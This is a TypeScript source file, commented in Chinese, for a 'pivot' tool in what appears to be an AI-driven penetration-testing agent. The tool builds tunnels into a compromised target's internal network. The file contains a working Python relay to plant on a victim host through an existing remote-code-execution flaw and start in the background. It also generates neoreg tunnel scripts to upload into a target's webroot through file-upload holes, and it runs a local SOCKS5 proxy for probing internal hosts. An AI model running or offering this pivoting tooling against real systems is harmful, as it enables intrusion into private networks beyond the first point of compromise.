/**
 * pivot：内网隧道。两种模式：
 * A. relay：本地 SOCKS5 服务端 → 靶机上的 python 中继 → 任意内网 host:port。
 *   1. action=gen_relay 生成 relay 脚本（含 relay_port）；
 *   2. 通过已有 RCE 把脚本写到靶机并后台启动（nohup python3 /tmp/relay.py &）；
 *   3. action=start 在本机起 SOCKS5（127.0.0.1:listen_port），上游走 relay；
 *   4. bash curl --socks5-hostname 127.0.0.1:listen_port / python 走该代理访问内网。
 * B. neoreg：HTTP 隧道（只需向目标 webroot 写一个 tunnel.<lang>，无需命令执行；php 支持比 suo5 好）。
 *   1. action=gen_neoreg + lang(php|jsp|jspx|aspx|ashx) [key] 生成混淆后的隧道脚本全文（调旁挂 neoreg.py generate）；
 *   2. 通过文件写入/上传漏洞落到 web 可访问路径；
 *   3. action=start_neoreg + url + key + listen_port 启动本地 python 客户端（SOCKS5 → 目标脚本 → 内网）。
 *   资源解析：cwd 与 dirname(execPath) 下的 ncode-tunnel/neoreg/；攻击机需 python3 + requests（Kali 自带，Windows 可用 NCODE_PYTHON 指定）。
 * scope 校验挂 relay_host/url（SCOPED_TOOLS）；SOCKS 流内的内网目标由隧道落地。
 */

import { type ChildProcess, spawn, spawnSync } from "node:child_process";
import { randomBytes } from "node:crypto";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { connect as netConnect, type Socket, createServer as tcpServer } from "node:net";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { Type } from "@sinclair/typebox";
import { projectDir } from "../config.ts";
import type { ToolDefinition } from "../pi-types.ts";
import { clearTunnel, getTunnel, setTunnel } from "./tunnel-state.ts";

const RELAY_TEMPLATE = `import socket, threading
HOST, PORT = "0.0.0.0", __RELAY_PORT__
def pipe(a, b):
    try:
        while True:
            d = a.recv(65536)
            if not d: break
            b.sendall(d)
    except OSError: pass
    try: b.shutdown(socket.SHUT_WR)
    except OSError: pass
def handle(c):
    try:
        c.settimeout(15)
        buf = b""
        while b"\\n" not in buf:
            d = c.recv(4096)
            if not d: c.close(); return
            buf += d
        line, rest = buf.split(b"\\n", 1)
        host, port = line.decode().strip().rsplit(":", 1)
        c.settimeout(None)
        u = socket.create_connection((host, int(port)), 10)
        if rest: u.sendall(rest)
        threading.Thread(target=pipe, args=(c, u), daemon=True).start()
        threading.Thread(target=pipe, args=(u, c), daemon=True).start()
    except Exception:
        try: c.close()
        except OSError: pass
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((HOST, PORT)); s.listen(64)
while True:
    c, _ = s.accept()
    threading.Thread(target=handle, args=(c,), daemon=True).start()
`;

interface PivotInstance {
	kind: "relay" | "neoreg";
	server?: import("node:http").Server | import("node:net").Server;
	proc?: ChildProcess;
	relayHost?: string;
	relayPort?: number;
	url?: string;
	startedAt: number;
}

const pivots = new Map<number, PivotInstance>();

const NEOREG_LANGS = ["php", "jsp", "jspx", "aspx", "ashx"] as const;

/** neoreg 资源解析：cwd 与 dirname(execPath) 双根下的 ncode-tunnel/neoreg/（含 neoreg.py + templates/） */
function resolveNeoregDir(): string | undefined {
	for (const root of [projectDir(), dirname(process.execPath)]) {
		for (const rel of ["ncode-tunnel/neoreg", "neoreg"]) {
			const p = join(root, rel, "neoreg.py");
			if (existsSync(p)) return dirname(p);
		}
	}
	return undefined;
}

/** 找 Python 3：NCODE_PYTHON → python3 → python；须确认版本是 3（PATH 上的 python 可能是 2） */
export function findPython3(): string | undefined {
	const candidates = [process.env.NCODE_PYTHON, "python3", "python"].filter(Boolean) as string[];
	for (const cmd of candidates) {
		try {
			const r = spawnSync(cmd, ["--version"], { timeout: 10_000, encoding: "utf8" });
			if (r.status === 0 && /Python 3\./.test(`${r.stdout ?? ""}${r.stderr ?? ""}`)) return cmd;
		} catch {
			// 下一个候选
		}
	}
	return undefined;
}

async function dialRelay(ch: { relayHost: string; relayPort: number }, host: string, port: number): Promise<Socket> {
	const up = netConnect({ host: ch.relayHost, port: ch.relayPort });
	await new Promise<void>((resolve, reject) => {
		// 无超时：跳板不可达（SYN 丢弃）时该 SOCKS 客户端会永久挂住，且 up socket 泄漏
		const timer = setTimeout(() => {
			up.destroy();
			reject(new Error(`relay 连接超时（${ch.relayHost}:${ch.relayPort}）`));
		}, 10_000);
		up.once("connect", () => {
			clearTimeout(timer);
			resolve();
		});
		up.once("error", (e) => {
			clearTimeout(timer);
			reject(e);
		});
	});
	up.write(`${host}:${port}\n`);
	return up;
}

const SOCK_FAIL = Buffer.from([5, 1, 0, 1, 0, 0, 0, 0, 0, 0]);

function socksHandler(channel: { relayHost: string; relayPort: number }) {
	return (client: Socket): void => {
		let stage = 0;
		let buf = Buffer.alloc(0);
		client.on("error", () => {});
		client.on("data", function onData(d: Buffer): void {
			if (stage === 0) {
				buf = Buffer.concat([buf, d]);
				if (buf.length < 2) return;
				if (buf[0] !== 5) {
					client.destroy();
					return;
				}
				// 完整问候：VER + NMETHODS + METHODS；同段里夹带的 CONNECT 请求不能丢（会永久挂住）
				const nMethods = buf[1];
				if (buf.length < 2 + nMethods) return;
				client.write(Buffer.from([5, 0]));
				stage = 1;
				const rest = buf.subarray(2 + nMethods);
				buf = Buffer.alloc(0);
				if (rest.length > 0) onData(rest);
				return;
			}
			if (stage !== 1) return;
			buf = Buffer.concat([buf, d]);
			if (buf.length < 6) return;
			if (buf[0] !== 5 || buf[1] !== 1) {
				client.destroy();
				return;
			}
			const atyp = buf[3];
			let host: string;
			let port: number;
			if (atyp === 1) {
				if (buf.length < 10) return;
				host = [...buf.subarray(4, 8)].join(".");
				port = buf.readUInt16BE(8);
			} else if (atyp === 3) {
				const len = buf[4];
				if (buf.length < 5 + len + 2) return;
				host = buf.subarray(5, 5 + len).toString("latin1");
				port = buf.readUInt16BE(5 + len);
			} else {
				client.write(SOCK_FAIL);
				client.destroy();
				return;
			}
			stage = 2;
			client.removeListener("data", onData);
			void dialRelay(channel, host, port)
				.then((up) => {
					client.write(Buffer.from([5, 0, 0, 1, 0, 0, 0, 0, 0, 0]));
					up.on("error", () => {});
					up.pipe(client);
					client.pipe(up);
					const bye = () => {
						client.destroy();
						up.destroy();
					};
					client.once("close", bye);
					up.once("close", bye);
				})
				.catch(() => {
					client.write(SOCK_FAIL);
					client.destroy();
				});
		});
	};
}

function text(
	s: string,
	isError = false,
): { content: { type: "text"; text: string }[]; isError?: boolean; details: Record<string, unknown> } {
	return { content: [{ type: "text", text: s }], ...(isError ? { isError: true } : {}), details: {} };
}

export function makePivotTool(): ToolDefinition {
	return {
		name: "pivot",
		label: "内网隧道",
		description:
			"内网隧道（两种模式）：\n" +
			'A. relay 模式（有命令执行 RCE 时）：action="gen_relay" + relay_port 生成 python 中继脚本 → 写入靶机 nohup 后台启动 → action="start" + relay_host + relay_port + listen_port 起本地 SOCKS5。\n' +
			'B. neoreg 模式（只需文件写入/上传，无需命令执行）：action="gen_neoreg" + lang=php|jsp|jspx|aspx|ashx [key] 拿隧道脚本全文 → 写到目标 webroot 可访问路径 → action="start_neoreg" + url + key + listen_port 启动本地 SOCKS5（需攻击机有 python3+requests，Kali 自带）。\n' +
			"两种模式都得到 127.0.0.1:listen_port 的 SOCKS5：bash 里 curl --socks5-hostname 127.0.0.1:listen_port http://<内网IP>:<端口>/，或 python 走该代理批量探测内网。\n" +
			'action="stop"（listen_port）/"status" 管理。攻击机不可达内网 IP 时先建隧道再访问，别直连超时浪费时间。',
		promptSnippet: "pivot: 内网隧道（neoreg HTTP 隧道/RCE python 中继，本地 SOCKS5 打内网）",
		parameters: Type.Object({
			action: Type.Union(
				[
					Type.Literal("gen_relay"),
					Type.Literal("start"),
					Type.Literal("stop"),
					Type.Literal("status"),
					Type.Literal("gen_neoreg"),
					Type.Literal("start_neoreg"),
				],
				{
					description:
						"gen_relay=生成 python 中继脚本；start=启动本地 SOCKS5（relay 模式）；gen_neoreg=生成 neoreg 隧道脚本；start_neoreg=启动 neoreg 客户端；stop=停止；status=列出",
				},
			),
			lang: Type.Optional(Type.String({ description: "gen_neoreg：目标语言 php|jsp|jspx|aspx|ashx" })),
			key: Type.Optional(
				Type.String({ description: "neoreg 连接密钥：gen 缺省随机生成（返回值里带出）；start 必填，与 gen 一致" }),
			),
			url: Type.Optional(Type.String({ description: "start_neoreg：隧道脚本完整 URL" })),
			relay_port: Type.Optional(
				Type.Number({ description: "中继脚本监听端口（gen_relay 注入源码；start 时为靶机中继端口）" }),
			),
			relay_host: Type.Optional(Type.String({ description: "start：靶机对外可达 IP（中继所在主机）" })),
			listen_port: Type.Optional(Type.Number({ description: "start/stop/start_neoreg：本地 SOCKS5 监听端口" })),
			routes: Type.Optional(
				Type.String({
					description: "路由网段 CIDR 列表（逗号分隔）：仅这些内网段自动走本隧道；缺省取隧道入口 host 的 /24",
				}),
			),
		}),
		executionMode: "sequential",
		async execute(_toolCallId, params) {
			const action = String(params.action ?? "");
			if (action === "gen_relay") {
				const rp = Number(params.relay_port);
				if (!Number.isInteger(rp) || rp <= 0 || rp > 65535) return text("参数错误：需要有效 relay_port", true);
				return text(
					`将以下脚本写入靶机并后台启动：\nnohup python3 /tmp/relay.py >/dev/null 2>&1 &\n\n${RELAY_TEMPLATE.replaceAll("__RELAY_PORT__", String(rp))}`,
				);
			}
			if (action === "gen_neoreg") {
				const lang = String(params.lang ?? "php").toLowerCase();
				if (!NEOREG_LANGS.includes(lang as (typeof NEOREG_LANGS)[number]))
					return text(`参数错误：lang 须为 ${NEOREG_LANGS.join("|")}`, true);
				const key = String(params.key ?? "").trim() || randomBytes(6).toString("hex");
				const dir = resolveNeoregDir();
				if (!dir) return text("未找到 ncode-tunnel/neoreg/neoreg.py（部署目录缺资源）", true);
				const py = findPython3();
				if (!py) return text("未找到 Python 3（neoreg 需要 python3 + requests；可用 NCODE_PYTHON 指定路径）", true);
				const outdir = mkdtempSync(join(tmpdir(), "neoreg-"));
				try {
					const run = spawnSync(py, ["neoreg.py", "generate", "-k", key, "-o", outdir], {
						cwd: dir,
						timeout: 120_000,
						encoding: "utf8",
					});
					if (run.status !== 0)
						return text(
							`neoreg 生成失败（exit ${run.status}）：\n${String(run.stderr || run.stdout || "").slice(-800)}`,
							true,
						);
					const file = join(outdir, `tunnel.${lang}`);
					if (!existsSync(file)) return text(`neoreg 生成成功但没有 tunnel.${lang}`, true);
					return text(
						`将以下 neoreg 隧道脚本（${lang}，key=${key}）写入目标 webroot 可访问路径，` +
							`然后 pivot action=start_neoreg（url+key+listen_port 用同一 key）。\n\n${readFileSync(file, "utf8")}`,
					);
				} finally {
					rmSync(outdir, { recursive: true, force: true });
				}
			}
			if (action === "start_neoreg") {
				const url = String(params.url ?? "").trim();
				const key = String(params.key ?? "").trim();
				const lp = Number(params.listen_port ?? 1080);
				if (!/^https?:\/\//.test(url)) return text("参数错误：需要 url（隧道脚本完整 URL）", true);
				let urlHost: string;
				try {
					urlHost = new URL(url).hostname;
				} catch {
					return text("参数错误：url 无法解析", true);
				}
				if (!key) return text("参数错误：需要 key（与 gen_neoreg 一致）", true);
				if (!Number.isInteger(lp) || lp <= 0 || lp > 65535) return text("参数错误：listen_port 无效", true);
				if (pivots.has(lp)) return text(`端口 ${lp} 已有隧道在跑（先 stop 或换端口）`, true);
				const dir = resolveNeoregDir();
				if (!dir) return text("未找到 ncode-tunnel/neoreg/neoreg.py（部署目录缺资源）", true);
				const py = findPython3();
				if (!py) return text("未找到 Python 3（neoreg 需要 python3 + requests；可用 NCODE_PYTHON 指定路径）", true);
				const proc = spawn(py, ["neoreg.py", "-k", key, "-u", url, "-p", String(lp)], {
					cwd: dir,
					stdio: ["ignore", "pipe", "pipe"],
				});
				let spawnFailed = false;
				proc.on("error", () => {
					// spawn 失败（python 存在但不可执行等）无监听会未捕获崩主进程
					spawnFailed = true;
				});
				let tail = "";
				proc.stdout?.on("data", (d: Buffer) => {
					tail = (tail + d.toString()).slice(-2000);
				});
				proc.stderr?.on("data", (d: Buffer) => {
					tail = (tail + d.toString()).slice(-2000);
				});
				proc.unref();
				// 3 秒探测：进程退出即失败；监听端口连通才算就绪（首次可用性测试可能更久，未就绪也登记可 stop）
				await new Promise((r) => setTimeout(r, 3000));
				if (spawnFailed || (proc.exitCode !== null && proc.exitCode !== 0)) {
					return text(
						`neoreg 启动失败${spawnFailed ? "（进程无法启动）" : `（exit ${proc.exitCode}）`}：\n${tail.slice(-800)}`,
						true,
					);
				}
				pivots.set(lp, { kind: "neoreg", proc, url, startedAt: Date.now() });
				// 缺省路由必须按隧道落地机（URL host）的 /24 算；本地监听地址恒为 127.0.0.1，用它算会得到 127.0.0.0/24
				setTunnel(`127.0.0.1:${lp}`, params.routes ? String(params.routes) : undefined, urlHost);
				const ready = await new Promise<boolean>((resolve) => {
					const s = netConnect({ host: "127.0.0.1", port: lp });
					s.once("connect", () => {
						s.destroy();
						resolve(true);
					});
					s.once("error", () => resolve(false));
					setTimeout(() => {
						s.destroy();
						resolve(false);
					}, 1500);
				});
				const routeDesc = `路由网段：${(getTunnel()?.routes ?? []).join(",") || "无（入口为域名，需显式 routes 指定内网段）"}${params.routes ? "（显式指定）" : "（缺省取隧道落地机 /24，可用 routes 参数改）"}`;
				return text(
					(ready
						? `neoreg 隧道已就绪：127.0.0.1:${lp} → ${url}`
						: `neoreg 进程在跑但 127.0.0.1:${lp} 尚未监听（可能仍在可用性测试，稍后 status 查看）`) +
						`\n内网 web 直接用 http/jsinfo/dirscan 打（127.0.0.1:${lp} 已登记为当前隧道，内网目标自动路由）；tcp 加 socks 参数走隧道。${routeDesc}；网段外目标不受影响，强制直连用 http 的 direct=true。` +
						`\nbash 用法：curl --socks5-hostname 127.0.0.1:${lp} http://<内网IP>:<端口>/\n` +
						(tail ? `日志尾部：${tail.slice(-400)}` : ""),
					!ready,
				);
			}
			if (action === "start") {
				const lp = Number(params.listen_port);
				const rp = Number(params.relay_port);
				const rh = String(params.relay_host ?? "").trim();
				if (!Number.isInteger(lp) || lp <= 0 || lp > 65535 || !Number.isInteger(rp) || rp <= 0 || rp > 65535 || !rh)
					return text("参数错误：需要 relay_host、relay_port、listen_port", true);
				if (pivots.has(lp)) return text(`端口 ${lp} 已有隧道在跑（先 stop 或换端口）`, true);
				const server = tcpServer(socksHandler({ relayHost: rh, relayPort: rp }));
				// 运行期 server 错误（EMFILE 等）无监听会崩进程；listen 失败仍由下方 once("error") 捕获
				server.on("error", () => {});
				server.unref();
				await new Promise<void>((resolve, reject) => {
					server.once("error", reject);
					server.listen(lp, "127.0.0.1", () => resolve());
				});
				pivots.set(lp, { kind: "relay", server, relayHost: rh, relayPort: rp, startedAt: Date.now() });
				// 缺省路由按 relay 跳板 IP 的 /24 算（本地监听地址恒为 127.0.0.1，不能作为路由依据）
				setTunnel(`127.0.0.1:${lp}`, params.routes ? String(params.routes) : undefined, rh);
				return text(
					`SOCKS5 已启动：127.0.0.1:${lp} → relay ${rh}:${rp}\n` +
						`内网 web 直接用 http/jsinfo/dirscan 打（127.0.0.1:${lp} 已登记为当前隧道，内网目标自动路由）；tcp 加 socks 参数走隧道。` +
						`路由网段：${(getTunnel()?.routes ?? []).join(",") || "无（relay_host 为域名，需显式 routes 指定内网段）"}${params.routes ? "（显式指定）" : "（缺省取 relay_host /24，可用 routes 参数改）"}；网段外目标不受影响，强制直连用 http 的 direct=true。\n` +
						`bash 用法：curl --socks5-hostname 127.0.0.1:${lp} http://<内网IP>:<端口>/\n` +
						`python 用法（无 pysocks 时）：socket 先连 127.0.0.1:${lp} 发 \\x05\\x01\\x00 + \\x05\\x01\\x00\\x03<len><host><port_hi><port_lo> 再收发。`,
				);
			}
			if (action === "stop") {
				const lp = Number(params.listen_port);
				const p = pivots.get(lp);
				if (!p) return text(`端口 ${lp} 没有在跑的隧道`, true);
				p.server?.close();
				p.proc?.kill();
				pivots.delete(lp);
				clearTunnel(`127.0.0.1:${lp}`);
				return text(`隧道 127.0.0.1:${lp} 已停止`);
			}
			if (!pivots.size) return text("当前没有运行中的隧道");
			const lines = [...pivots.entries()].map(([lp, p]) => {
				const desc =
					p.kind === "neoreg"
						? `neoreg ${p.url} → 127.0.0.1:${lp}`
						: `relay ${p.relayHost}:${p.relayPort} → 127.0.0.1:${lp}`;
				return `${desc}（${p.kind}，已运行 ${Math.round((Date.now() - p.startedAt) / 1000)}s）`;
			});
			return text(lines.join("\n"));
		},
	};
}
